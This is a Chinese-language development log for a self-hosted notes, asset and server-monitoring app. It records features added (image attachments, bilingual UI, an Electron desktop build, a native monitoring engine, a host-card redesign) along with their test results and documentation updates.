④ **前端渲染**：`web/components/Markdown.tsx` 先 `DOMPurify.sanitize` 再 `addImageAttrs(rewriteAttachmentUrls(safe, API_BASE))`（属性在清洗之后补，前缀只在挂 `/pinfolio/api` 时才加），点图开新的 `web/components/Lightbox.tsx`（portal 到 body，因为 `.content` 是 `overflow-y:auto`；Esc 关、开着时 body overflow hidden）；`web/lib/images.ts` 放 7 个纯函数（`IMAGE_TYPES` / `normalizeImageType` / `pickImageFiles` / `insertSnippet` / `imageMarkdown` / `rewriteAttachmentUrls` / `addImageAttrs`，有单测）；`web/lib/api/attachments.ts` 的上传**故意不走 `request()`**（那个门面函数强改 JSON 头），401 时 dispatch `UNAUTHORIZED_EVENT`。

验证：`pnpm typecheck` 0 错误；`pnpm test:unit` **470/470**（新增 `tests/unit/attachments-core.test.mts` 15 例、`tests/unit/images.test.mts` 19 例、`tests/unit/attachments-store.test.mts` 14 例——第三个用 `mkdtempSync` + `process.env.PINBOARD_DATA` 后再 `await import`，见坑 59）；`node tests/run.mjs --only=core` **12/12 通过、92s**（新增 `tests/e2e-image.mjs` 已注册进 `CORE`，覆盖接口层 12 条断言 + 界面层粘贴 / 拖拽 / 选文件 / 灯箱 Esc / 行内编辑插第二张 / 删便签后图片 404）；`pnpm build` 通过（`dist/web` JS 514.78 kB / CSS 72.28 kB、`dist/server.js` 235.5 kB）。**首跑 11/12 的教训**：`dist/web` 还是加功能之前的产物，`setInputFiles` 超时 30 秒——e2e 带界面断言前必须先 `pnpm build`。
文档同步：`features.zh.md` / `features.md` 新增「便签 / Notes」段，`api.zh.md` / `api.md` 加两个接口并把过期的「无鉴权」改成「除 `/health` 与 `/auth/*` 外都要登录 + 写接口只认 JSON、图片上传是唯一例外」，`architecture.md` 13 处（`data/uploads/`、attachments 四个模块、migrations v3、`collect.ts` 第 7 段、`Markdown.tsx` 的两步、`Lightbox.tsx`、`images.ts`），`pitfalls.md` 补坑 57（SVG 一律拒 + `image/*` 是唯一豁免 JSON 的写接口）/ 58（图片归属只能从正文推，`note_id` 只是缓存）/ 59（单测 import 服务端模块会打开真实库），两份 README 便签小节各加一条，`CHANGELOG.md` 新增 `[未发布]` 段，`AGENTS.md` 的坑数 / schema / 纯函数 / 路由 / 页面 / 九域 / 测试计数（470 单测 + 16 套 e2e）与状态段一并更新。
**已完成（2026-10-26，界面中英双语 i18n）**：用户先问「前端有没有英文版」，确认**完全没有**（`index.html` 写死 `lang="zh-CN"`、`web/` 里 `navigator.language|i18n|Intl.` 零命中、无语言包、无 `t()`）后，列出四种方案（A 维持现状 / B 只英文化壳层 / C 全量 i18n / D 先搭骨架），**用户选 C 并指定新开分支** → `feat/i18n`。

① **机制**：`shared/i18n/{core.ts,en/*.ts}` 用「中文原文当 key」的扁平字典（缺条目回落中文原文，永远不显示 key），`t(str, vars?)` 是**普通函数**（不是 hook），占位符 `{n}`，英文单复数写成**函数条目**；前端 `web/lib/i18n/index.ts` 暴露 `t` / `useLocale()` / `localeTag()`，**只在 `web/App.tsx` 根部订阅一次**，切语言整棵树重渲染；服务端 `server/i18n.ts` 用 `AsyncLocalStorage` + `Accept-Language`，路由里照旧 `import { t } from '../i18n.js'`。语言选择存 `localStorage.pinboard-locale`，没存过就跟浏览器（`zh*` → 中文，其余英文），`<html lang>` 跟着变。

② **入口**：设置页「外观」卡里加了「语言 / Language」两枚 chip（中文 / English），主题那行照旧。

③ **规模与分工**：便签页先做试点（验证机制），剩下的 974 处 / 101 文件按区域派给**七个并行子代理**（服务页、设置+备份、主机+观测、邮件、资产、服务端观测+指标、服务端核心），每人只改自己那份字典文件，没有互撞。收口扫描 `node tools/i18n-scan.mjs --files` 剩 **13 处 / 7 文件，全部是故意留的**（Kuma 观测项名字＝数据、`STEP_LABEL` 常量值、扫描器误报 3 处、FRPC 模板、心跳正则）。字典总量约 968 条。

④ **翻译时踩的四类坑**（都写进 `docs/pitfalls.md` 61–64）：正则里的引号让扫描器误报、中文协议常量要改成 `\u` 转义、服务端用错误文案前缀判状态码在 i18n 后必须两边都 `t()`、模块级常量表存中文原文 + `.label` 写 getter（别在定义时调 `t()`）、空译文不能当「去掉后缀」用。

⑤ **顺手修的**：`MonitorStats` 三处 `t('个')` 改整句占位符（`{n}个`）；`mail.ts` 与 `shell.ts` 重复的「共 {n} 封」只留 shell 一份；`command-palette/items.ts` 的 `assetSub()` 在认不出的 kind 下会拼出字面量 `undefined`（改成返回空串，测试同步改）；`tests/run.mjs` 的快照漏拷 `data/uploads/` 目录（带图便签在隔离实例里 404，坑 64）。

验证：`pnpm typecheck` 0 错误；`pnpm test:unit` **490/490**（`tests/unit/i18n-core.test.mts` 20 例，含「译文里不能留中文」与「同名键译文必须一致」）；`node tests/run.mjs --only=core` **13/13 通过、129s**（新增 `tests/e2e-i18n.mjs`：设置页切英文 → 侧栏 / 标题 / 占位符 / `<html lang>` 全变英文 → 刷新仍是英文 → 切回中文全变回来，另带 `Accept-Language` 验同一个 404 接口中英两边都给对应语言的报错）；`pnpm build` 通过（`dist/server.js` 341.5 kB、`dist/web` JS 524.53 kB / CSS 72.28 kB）。**视觉验收**用一次性脚本 `tmp/i18n-shots.mjs`（隔离实例 + 真实库只读快照）把八个页面中英各截一张：英文页面上剩下的中文逐条看过，**全是数据**（便签正文、邮件主题与 IMAP 信箱名、资产名与自定义字段 label、标签名、服务器 / 服务 / 观测项的中文名）。

文档同步：新增 `docs/i18n.md`（机制、占位符与复数、服务端、字典分工、巡检脚本、已知边界、测试怎么写）；`pitfalls.md` 补坑 61–64；`CHANGELOG.md` 新增「界面中英双语（新）」；`AGENTS.md` 的坑数 / 单测 / e2e 计数与表格行、两份 README 的 Global 段、`docs/features.md` / `features.zh.md` 同步。


**已完成（2026-10-27，v0.5.0 架构升级：Web / Windows 桌面端双形态，Electron 桌面端分发）**：用户要求「从 dev 切出一个新分支，做架构升级，不仅做网页端，做成桌面端开源分发给别人」。在全新隔离工作树 `.worktrees/desktop`（分支 `feat/desktop`）下完成全套升级，保持主工作区与 dev 分支干净。

① **架构拆分与服务端解耦**：服务端抽离 `server/app.ts`（`createApp` 工厂函数，返回 app + api），解耦网络监听与 CLI 入口；新增 `server/desktop-session.ts`（回环免密会话生成，严格限制仅回环地址可用）；新增 `server/snapshot/target.ts`（支持 `PINBOARD_SNAPSHOT` 环境变量控制快照路径或禁用）；`server/index.ts` 瘦身为纯 CLI/Web 启动器。Web / Docker / 生产服务完全无感保持原样。

② **桌面端核心实现（`desktop/`）**：
- `desktop/main.ts`：单实例锁（`app.requestSingleInstanceLock`）、主窗口创建、尺寸位置记忆、随机回环端口服务启动、会话免密 Cookie 注入、外链安全抛转系统浏览器、关窗最小化到托盘、`before-quit` 安全关闭服务释放端口。
- `desktop/start-server.ts`：动态加载服务端模块（确保环境变量早于 `server/db.ts` 单例求值），监听随机端口（`port: 0`）。
- `desktop/auth-probe.ts`：`assertAuthStillOn` 启动自检与诊断重试，针对 Defender/杀软冷启动扫描造成的瞬时连接抖动提供最多 10 次的带超时重试，展开 5 层 `err.cause` 提取 code/errno/syscall 诊断，严格断言 401 状态码，绝不旁路安全检查。
- `desktop/tray.ts`：系统托盘与上下文菜单（显示、开机自启切换、检查更新、退出），单/双击显示窗口，开机自启注册表同步。
- `desktop/window-state.ts` 与 `desktop/nav.ts`：窗口边界持久化与防越界校验；严格的回环导航白名单拦截。

③ **自动更新与跨模块打包（`desktop/updater*.ts`）**：
- `desktop/updater.ts`：集成 `electron-updater`，支持启动 30 秒后台静默检查与托盘手动检查，失败日志智能去重；针对上游字段重命名实现 `decideInstall` fail-open 保护，带 3 秒看门狗 relaunch 兜底。
- `desktop/updater-interop.ts`：解决 CJS 具名导出在 ESM 主进程静态分析失效的问题，按具名→default→module.exports 顺序安全提取。
- `desktop/updater-vendor.cts`：使用 esbuild 独立将 `electron-updater` 及其 CJS 依赖打包成单文件 `dist-desktop/updater-vendor.cjs`，使得 `electron-updater` 保持为 devDependency，Web 与 Docker 镜像生产依赖图丝毫不膨胀。

④ **打包与自动化冒烟验证**：
- `electron-builder.yml`：配置 NSIS 安装包，打包 `dist/` 与 `dist-desktop/`，生成独立单文件安装包；卸载自动保留 `%APPDATA%/pinfolio` 用户数据。
- `tools/desktop/make-ico.mjs`：纯 Node 手拼单条 PNG 条目 Windows ICO（`desktop/assets/icon.ico`）。
- `tools/desktop/smoke.mjs`：端到端冒烟验证脚本，通过 CDP 驱动真实打包后的 exe，全自动校验免密登录、DOM 渲染、便签写入与读取，环境自动恢复。

验证：`pnpm typecheck` 0 错误；`pnpm test:unit` **580/580**（单测从 490 增至 580，新增 90 个桌面端纯逻辑与跨模块单测）；`pnpm smoke:desktop` 退出码 0，端到端截图取证通过；`pnpm build:desktop` 输出 `pinfolio-Setup-0.5.0.exe`（123,315,883 B ≈ 117.6 MB，解包 asar 14.9 MB）；冷启动至 DOM 可交互约 1.2 秒；空闲常驻内存约 90-110 MB；生产服务 7788 pid 29312 与真实库全程未受任何干扰。
文档同步：新增 `docs/desktop.zh.md`；`docs/pitfalls.md` 新增坑 66–78；`docs/architecture.md` 补齐双形态与桌面端模块职责；两份 README 增加桌面端快速开始与文档入口；`AGENTS.md` 与 `CHANGELOG.md` 同步。

**已完成（2026-11-09，观测引擎全面原生内化与单进程单库重构）**：用户要求「kuma项目已经过时了，删了吧」，将观测台彻底内化为原生服务、完全消除外部依赖。
① **架构彻底统一**：全面移除对外部 Uptime Kuma 3001 端口、计划任务 `KumaObs` 及 `kuma\` 目录的依赖。原 `server/kuma/*` 胶水层全面重构升级为 `server/monitor/*` 原生探针引擎（`engine.ts`、`store.ts`、`probes/`、`outbound.ts`、`policy.ts`、`snapshot.ts`、`recipe.ts`、`provision.ts`、`patch.ts`、`payload.ts`、`redact.ts`、`backup.ts`、`links.ts`、`quick.ts`）。
② **原生多协议支持**：内置 HTTP(S)、TCP 端口、SSH 远程命令、Push 推送等探针实现；心跳与监控项状态直接落库至 `pinboard.db`（`monitors` 与 `monitor_beats` 表），彻底告别双库双进程，单进程 7788 自治运行。
③ **全局出站代理与单项钉死**：落地出站 SOCKS5 代理路由，支持全局直连/代理模式切换（设置页），同时支持在抽屉内对单个监控项独立钉死出站规则（直连或走代理）。
④ **自动化快照体系**：观测配置与状态快照收拢为 `SNAPSHOT-MONITORS.md`（写操作防抖 1.5 秒自动重写），与系统总览 `SNAPSHOT.md` 并行自治。
⑤ **测试与安全防护**：全面内化并迁移全套单测与集成测试，测试套件增加至 740 项全绿（740/740 passed，0 failures）；删除监控项前自动 `VACUUM INTO` 备份 `pinboard.db` 留存最近 5 份快照。

**已完成（2026-11-09，结构优化、单测并发稳定性加固与迁移收敛）**：用户要求「看看要不要优化结构升级项目」并选定方案 B（深度优化 · 工程卫生 + 架构收敛 + 前端懒加载）。
① **工作区卫生治理**：清理根目录下因历史测试环境变量未展开生成的 `%SystemDrive%`、Chrome 显卡缓存 `NVIDIA Corporation`、未定义路径 `undefined` 及历史日志 `t12-baseline.log`，清除 `pinboard` 仓库中未跟踪的 `.bak` 文件。
② **单测并发稳定性加固**：针对 `monitor-drawer-pin-dom.test.mts`、`outbound-card-dom.test.mts` 与 `outbound-badge-dom.test.mts` 等 Vite SSR 测试桩，在 `createServer` 中显式配置 `server: { middlewareMode: true, hmr: false, ws: false }`，彻底解决并发单测争抢 WebSocket 默认端口 24678 导致的偶发测试失败与挂起。
③ **消除构建警告与动态导入冲突**：修复 `LinkedTelemetry.tsx` 中 `resolveApi` 对 `../../lib/api.js` 的动态/静态导入混用，彻底消除 Vite 构建时的 `[INEFFECTIVE_DYNAMIC_IMPORT]` 警告。
④ **日志安全自动轮转**：在 `tools/pinboard.ps1` 增加 `Rotate-Log` 机制，启动前检测若 `logs/pinboard.log` 超过 20MB 则自动归档为 `.log.1`；严格保证文件存为 UTF-8 带 BOM（字节 239, 187, 191），保证 Windows PowerShell 5.1 解析绝对无语法错误。
⑤ **表结构演进规范收敛（v4 迁移）**：抽离 `server/schema/monitor.ts`（导出 `MONITOR_SCHEMA`），将 `monitors` 和 `heartbeats` 表结构与索引正式收纳入 `server/migrations.ts` 的 `v4` 版本演进管线，享受版本化与自动 `pre-migrate` 备份保护；`server/monitor/store.ts` 接入复用。
⑥ **前端大页面路由代码分割（React.lazy）**：在 `web/App.tsx` 中对低频/重型页面（`MailPage`、`BackupPage`、`ServicesPage`）应用 `React.lazy` 懒加载，包裹统一 `<Suspense>` 占位；主 JS bundle 从 617 kB 直降至 448 kB（-27%），并生成独立的小 chunk，消除 Vite chunk > 500 kB 提示，大幅优化反代公网访问首屏耗时。
验证：`pnpm typecheck` 0 错误；`pnpm test:unit` **741/741 passed**；全量构建 `pnpm build`（web 340ms + server 25ms）0 警告；7788 运行时健康探测 200 OK。

## 2026-11-09 主机卡片改版（照用户给的 VPS 监控截图重排卡面）

用户贴了一张 VPS 监控面板截图问「主机观测区能不能做成类似这样」，随后定调「A，背景不用，先做字段这些」：**只改卡面字段与版式**（毛玻璃壁纸背景不做；流量 / 连接数 / IP / 「加入对比」等需要改采集端的 B 档暂不做）。

① **服务端拼「探针」字段**：新增 `server/metrics/hostprobe.ts`（纯函数，8 例单测）——`pickProbeMonitor()` 只收 `port` / `http` 观测项并按 `port 443 < 其它 port < http` 排权重，`matchGroupMonitors()` 在主机没登记 `monitors` 时按组名 / 名字前缀兜底，`summarizeProbe()` 算出 `{monitorId, name, type, latencyMs, lossPct, beats, at}`（最近 24 拍、`lossPct = DOWN/(UP+DOWN)`，`PENDING` / `MAINTENANCE` 不进分母）。`server/metrics/routes.ts` 的 `buildPayload()` 对每台机取「登记项 + 服务 chip 映射项」的并集，算出 `probe` 随 `GET /api/hosts` 下发（无样本分支也带，值可为 `null`）。**踩坑**：第一版拿「最近一条心跳」当延迟，az 显示 4863 ms——那是一条 SSH 观测项的 `ping`（= 连上 + `systemctl` 的耗时），已排除并记进坑 82。

② **前端卡面重排**：`HostCard.tsx` 改成「抬头（灯 + id + 厂商徽标 + 关联资产 + ago + ops）→ `.host-meta`（国旗 + 机房 · OS · 负载 1m · 单元异常）→ `.host-meters` 三条 Meter（CPU / 内存 / 磁盘，4px track）→ `.host-probe`（延迟 · 丢包 · 复用 `BeatStrip` 的 24 拍色条）→ 24 小时曲线 → top 进程」；新增 `web/pages/hosts/region.ts`（`hostVendor` / `hostRegion` / `hostFlag`，3 例单测）；`web/styles/hosts.css` 删掉 `.host-figs` / `.host-bars` 一族、加 `.host-meta*` / `.host-meters*` / `.host-probe*`；`shared/i18n/en/hosts.ts` 补 5 条英文。

③ **验证**：`pnpm typecheck` 0 错误、`pnpm build` 通过、`tools/pinboard.ps1 restart` 后 7788 正常；隔离实例（`tmp/check-hosts.mjs`，vite 私有实例 + Playwright 登录）实测 5 张卡、5 个 `.host-probe`、console / pageerror 0；版式审计：卡 378.66×320、每条 meter 347×23、track 高 4px、beats 高 14px，1440 与 420 视口都无横向溢出（截图 `tmp/hosts-check.png`、`tmp/hosts-check-narrow.png`）。

④ **看图修三处瑕疵**（用户 2026-11-09「修复，」）：
- **无探针的卡不再渲染空色条**：`HostCard.tsx` 加 `hasProbe = !!probe && (beats.length > 0 || latencyMs !== null)`，探针行整行条件渲染。起因：aws 那 4 个观测项全停用，后端 `probe` 是个空壳（`latencyMs: null`、`beats: []`），卡上却渲染「延迟 无数据 丢包 无数据」加一条全灰空色条，看着像坏了。
- **同排卡片曲线与底栏对齐**：`.host-card` 改纵向 flex，`HostCard` 把「曲线 + 底栏」包进 `.host-bottom`（`margin-top: auto`）。起因：oj（`/` + `/var/oled`）、os（`/` + `/mnt/data`）比别的卡多一行磁盘，自然往下堆会让同一排的 24h 曲线不在同一水平线上；现在富余空间全吃在中间，多盘卡的曲线与底栏仍与邻卡齐平。
- **底栏 top3 不再截成「…」**：`.host-foot-top` 由单行 `text-overflow: ellipsis` 改成最多两行（`-webkit-line-clamp: 2` + `min-height` 固定两行高，跨卡同高）；`.host-foot` 的 `align-items` 从 `baseline` 改 `flex-start`；720px 以下卡片竖排时用媒体查询把 `min-height` 归零，不留空白。

验收：`pnpm typecheck` 0 错误、`pnpm build` 通过（7788 直接吃新 hash 的 dist，无需重启）；`pnpm test:unit` **760/760**、`tsx tests/snippet-test.mts` 7/7；隔离实例截图 `tmp/hosts-check.png` 实测 5 卡中 4 个 `.host-probe`（aws 无）、aws 卡无空色条、第一排 az/oj/os 的 `sparkY` 同为 363 / `footY` 同为 408、第二排 ox/aws 同为 682 / 727（`tmp/check-hosts.mjs` 新增 `perCard` 段量这些盒子）；`.host-foot-top` 高 32px（两行）、`topClamped` 全为 false；420 视口 `scrollWidth` 420 无横向溢出、console / pageerror 0。
**已完成（2026-11-09，存储治理、性能加速与安全加固）**：用户要求「好，都优化」，落地第二轮深度优化（存储生命周期、数据库读写参数、网络传输压缩与静态缓存治理）。
① **SQLite WAL 高性能 PRAGMA 配置**：在 `server/db.ts` 开库时配置 `PRAGMA synchronous = NORMAL`（WAL 模式推荐，在保证 crash 安全的同时消除每次事务强同步等待）、`PRAGMA cache_size = -20000`（约 20MB 页面缓存，极大降低高频查询磁盘命中）、`PRAGMA temp_store = MEMORY`（临时表在内存处理，避免磁盘溢出）。配套新增 `tests/unit/db-pragma.test.mts`（3 例断言）。
② **观测心跳存储生命周期治理（7 天自动裁剪）**：在 `MonitorStore` 增加 `pruneHeartbeats(retentionDays = 7)`，并在 `ProbeEngine` 中启动时挂载每日生命周期维护定时器（5 秒首跑，后续 24 小时递归调度并 `unref()`），自动清理 7 天以上的过期心跳行，防止自愈记录无限增长挤占数据库文件大小。配套在 `tests/unit/probe-engine.test.mts` 补齐裁剪单测，使用单定时器链避免 interval 漂移，与既有后台任务守卫完全契合。
③ **全局响应 Gzip 压缩支持**：导出 `server/app.ts` 的 `createApp()` 并挂载 Hono 内置 `compress()` 中间件，自动根据客户端 `Accept-Encoding: gzip` 对 API 和服务端文本响应执行 gzip 压缩，大幅降低网络流量并提升公网/反代加载速度。配套新增 `tests/unit/app-compression.test.mts`（2 例断言）。
④ **静态资源缓存判定微调**：抽离 `server/static.ts` 中的 `isCacheablePath(p)` 纯函数，精准排除固定文件名的 `/favicon.ico` 和 `/robots.txt`，防止其被判定为 1 年 `immutable` 长缓存导致浏览器缓存旧版图标或爬虫规则。配套新增 `tests/unit/static-cache.test.mts`（2 例断言）。
验证：`pnpm typecheck` 0 错误；`pnpm test` 全量单测通过（**760/760 passed**，新增 7 例）；`curl.exe -i -H "Accept-Encoding: gzip"` 验证运行时 7788 响应正确返回 `content-encoding: gzip`；生产服务运行健康。



**已完成（2026-11-09，CI 红灯根因修复）**：GitHub Actions 的 test job 自 2026-11-07 的 `bb1bc0a` 起连续失败（e2e 与 docker build 一直绿），根因两条：① `server/monitor/policy.ts` 的 `time` 原子用 `ctx.now.getHours()`（进程本地时区）判营业时段，而 `probe-policy` / `probe-snapshot` 的用例按 +08 写死期望值，GitHub 的 UTC runner 上 business-hours 得 1200 而非 60、快照时间戳差 8 小时；② `desktop/quick-note.ts` 顶层静态 `import * as electron`，CI 里 Electron 二进制下载 504 后整个 `quick-note.test.mts` 连坐失败（#9 丢 4 例）。
① 的修法：策略支持根级 `timeZone`（atom 级可覆盖，`isValidTimeZone` 校验，非法时区整条策略作废、退回 baseInterval）；`business-hours` 预设钉 `Asia/Shanghai`；`clockParts()` 用 `Intl.DateTimeFormat` + `formatToParts` 取时分与星期，未配时区时才回落到本地字段；`ci.yml` 加 workflow 级 `env: TZ: Asia/Shanghai`。
② 的修法：`quick-note.ts` 改成 `import type` + `createRequire(import.meta.url)('electron')` 惰性加载（`loadElectronMain()` 缓存，取不到返回 `null`），deps 注入优先；`pnpm build:desktop:main` 产物里仍带 `createRequire(import.meta.url)`。
配套：单测彻底去掉时区依赖（绝对时刻 / 本地字段构造 Date / 快照期望值由 `localStamp()` 推导），`snapshot.ts` 的 `formatPolicyLabel` 用 `withoutTimeZone()` 认出加字段之前存的老预设 JSON 并标「（本地时区）」、`redact.ts` 的摘要把 `timeZone` 显示出来（抽屉里能看到策略钉的是哪个时区）。
验证：`pnpm typecheck` 0 错误；`pnpm test` 在 **TZ=UTC 与 TZ=Asia/Shanghai 下均 762/762 passed**（新增 2 例），第三时区 `America/New_York` 抽查 11/11 绿；`pnpm build` exit 0（dist/server.js 422.5kb）、`pnpm build:desktop:main` exit 0（46.1kb）。

## 2026-11-10 文档审计：背景与 2026-11-09 状态快照迁入

> 2026-11-10 从 `AGENTS.md` 迁入，目的：入口文件只留路由、当前态与最要命红线。以下保留原文，作为历史记录；旧观测计数已被当日核对推翻，现役口径见 `AGENTS.md` 的「当前状态」。

### 背景/来源（原文）

2026-10-19 由用户提出需求（"类似便签夹的项目，网页端，写东西订起来，加标签，再给个资产列表页"）后新建。项目就在本目录（`server/` + `web/` 单进程单端口），观测引擎已原生内化进本服务，外部 Kuma（3001）与计划任务已全量下线退役并删除；本文件是唯一工程约定。调研过 usememos/memos（时间线便签，无资产）、sysadminsmedia/homebox（资产台账，无随手记）、blinko、flatnotes，结论是没有单项目同时覆盖两边，缝合两套 Go 应用会得到两套账号/两套标签且无法互链，因此按用户选择走**单应用自研**：交互抄 Memos、数据模型抄 HomeBox，代码全部本目录自写，无第三方运行时代码拷贝。2026-10-21 用户又提出「多个邮箱合成一个收件箱」（此前在 azfree 上试过 Cypht，嫌页面太重、跨境太慢，已整体拆除），需求定稿为 `docs/mail-page-requirements.md` v1.1，随后照该文档做出只读的 `/mail` 页。

### 状态（2026-11-09 原文，含已过期计数）

**当前状态（2026-11-09）**：7788 运行中，八页（便签 / 邮件 / 资产 / 观测 / 主机 / 服务 / 备份 / 设置）全部可用，单进程单数据库（`pinboard.db`）闭环自治；**界面中英双语**（默认跟随浏览器语言，设置 → 外观里手动切，服务端错误也跟着 `Accept-Language` 变，数据与日志不翻——见 `docs/i18n.md`）；
**原生观测台全面内化上线**（2026-11-08 加）：内置 HTTP / TCP / SSH / Push 原生探针引擎，心跳与状态直接落入 `pinboard.db`；支持全局出站代理（直连 / SOCKS5）并在观测项抽屉中提供单项独立钉死开关（跟随全局 / 钉：直连 / 钉：代理）；外部 Uptime Kuma（3001 端口）、旧 `kuma\` 项目及计划任务 `KumaObs` 均已彻底下线删除；快照自动落盘至 `SNAPSHOT-MONITORS.md`；
**便签能存图片**（2026-10-26 加）：输入框里粘贴 / 拖入 / 点「图片」选文件都行，行内编辑同样支持；正文里存的是 `/api/attachments/<id>` 的 Markdown（与部署前缀无关），图片真身 `data/uploads/` 随备份包走、孤儿 7 天回收；观测台心跳色条可逐拍悬停看时间与消息（悬停那一段会放大、把邻居挤开），筛选条下面还有一排「快捷入口」卡（`quick-links.json`，整卡外链、**不参与观测**；2026-10-26 起 Immich 挪进服务页，本机这份是空数组）；服务页只登记部署关系（`data/services.json`，每次请求热读、`SERVICES_FILE` 可换路径，页面里能增删改、写盘前自动备份到 `data/services-backups/`），不探测、不建观测项；主机页只展示服务器指标（每 5 分钟采集）：**2026-11-09 卡面按用户给的 VPS 监控截图重排**成「抬头（id + 厂商徽标 + 关联资产）→ 国旗 + 机房 + OS + 负载 → CPU / 内存 / 磁盘三行细进度条 → 延迟 · 丢包 · 探针色条 → 24 小时曲线 → top 进程」，延迟与丢包来自这台机在观测台里的心跳（只认 port / http 项，见坑 82）；**2026-10-26 起卡底不再画服务 chip**，部署关系归「服务」页，主机能在页面上加 / 暂停 / 删（`data/metrics.json` 原子写回，不用重启），加的时候还能顺手勾端口 / HTTP 站点 / systemd 服务观测项，保存后弹「接入这台机器」：一条命令装好采集端、立刻上报首帧。工程整理已收口——
服务端按职责拆分（`server/monitor/*`、`server/mail/*`、`server/routes/meta.ts`、`server/static.ts`），
前端 api 与样式分片，`tests/` 里有 757 处 `test(`/`it(` + 17 套 e2e（`pnpm test` / `pnpm test:e2e`）。旧文记「18 项（14 项活跃全部 UP 全绿，4 项 aws 节点停用中）」；2026-11-10 核实实际为 14 项 / 5 组 / 10 启用 / 4 aws 停用。
已知长期红：本机 app-api `/healthz` 返回 503（上游账号问题，不是观测台的问题）。
未做：Gmail 跨页翻页（`hasMore:true` 的下一页）待信箱多于一页时复测。


**历史进展（2026-10-19 起，逐条记录）见 [`docs/status-history.md`](status-history.md)**
—— 新增进展写那里，别往这里堆；这里只留「当前状态 + 截止日期」。

已知问题与坑（都踩过，勿回退）——**完整 87 条见 `docs/pitfalls.md`**（编号稳定；本文件与代码注释里的「见坑 N」都指那里的第 N 条，新增只往后加）。最要命的 5 条先记在这里：
1. **默认只监听 127.0.0.1 + 必须登录**：要远程访问就前置反代并开 HTTPS（`TRUST_PROXY=1` 才读 `X-Forwarded-*`），不要直接映射 7788（坑 6）。
2. **邮件页一行 `STORE` 都不许有**：只读靠 `getMailboxLock(readOnly:true)` + `BODY.PEEK`，「本页已读」只写本地 `mail_local_read`（坑 12）。
3. **`tools/pinboard.ps1` 必须 UTF-8 带 BOM**（`edit`/`write` 写出来的没有 BOM，改完补 `239,187,191`）、`run-pinboard.vbs` 必须 CRLF，否则脚本静默不执行（坑 10）。
4. **观测台内化原生引擎直读 SQLite**：历史 Kuma 全量覆盖已解决，现在基于 `node:sqlite` 的 `MonitorStore` 事务性操作，修改只动必要字段并防抖触发快照（坑 21）。
5. **观测项状态与心跳原生常驻**：内存引擎与 `pinboard.db` 保持单源一致，已彻底摆脱旧 Kuma 的 5 分钟 apicache 延迟与连接池假死（坑 9、坑 28）。

## 2026-11-10 演示站缺省外观：折射玻璃 + 作者那张壁纸

用户：「演示站用和我本地一样的那张壁纸，默认展示折射玻璃的主题。」三处改动，**自用实例的缺省一行没动**。

**① 壁纸**：`web/public/wallpapers/` 在 `.gitignore` 里（作者自备图，公开仓库不收），所以演示容器构建出来根本没有 `dist/web/wallpapers/`，`/wallpapers/street.jpg` 一直 404 —— 演示站虽然 `data-wallpaper=on`，实际是**纯色底**，玻璃等于看不出来。改法：把图放到 `/opt/pinfolio-demo/wallpapers/street.jpg`，compose 加一条只读 bind mount 到 `/app/dist/web/wallpapers`（挂载点跟静态托管目录一致，重建镜像不丢，也不用往 git 里塞图）。

**② 缺省外观（演示站不等于自用实例）**：`web/lib/theme-prefs.ts` 的 `DEFAULT_REFRACT` 是 `off`（Chrome 156 画不准，spec 3.6），不能为了演示站改常量——同一份构建也服务自用实例。新增 `server/demo.ts` 的 `demoBootPrefs()`（`{style:glass, refract:on, wallpaper:wallpapers/street.jpg}`，只有 `PINBOARD_DEMO=1` 才返回），由 `server/static.ts` 的 `injectDemoPrefs()` 在渲染 index.html 时注入 `window.__PINBOARD_DEMO_PREFS__`；前端 `demoOverride()` 只在 localStorage 没存过时采用，**访客在设置页改过就以他的为准**。走 inline script 而不是接口，是为了赶在首帧之前（走接口会先按暖纸画一帧再跳玻璃）。注入值里的尖括号一律转义，否则壁纸地址里一个 `</script>` 就能把脚本块切断。

**③ 顺手修的既有 bug**：`readStoredRefract()` 原来写的是「只认 `off`，其余回 `DEFAULT_REFRACT`」——缺省是 `off` 时，**存进去的 `on` 会被读回 `off`**，于是设置页刚打开的折射，刷新一下自己灭了（开关从上线起就没真正生效过）。改成「只认 `on` / `off`，其余才回落缺省」。

验证：`pnpm test` 813 条单测全绿（新增 7 条：注入值生效 / 存过的偏好压过注入 / 脏值忽略 / script 转义 / 存 on 读回 on 的回归）。隔离实例（`PINBOARD_DEMO=1` + 独立 `PINBOARD_DATA`，7795 端口）实测：空 localStorage 首帧 `dataset = {style:glass, glassRefract:on, wallpaper:on}`、`/wallpapers/street.jpg` 200（512,959 B）、灌 seed 后便签卡片是「壁纸上的磨砂玻璃」；折射开 / 关对抽屉边缘做过逐像素比对（壁纸下 720x1560 放大裁片，mean 2.1/765，无接缝、无整体错位），观感可用。演示站线上复测见 `E:\services\os\README.md`。
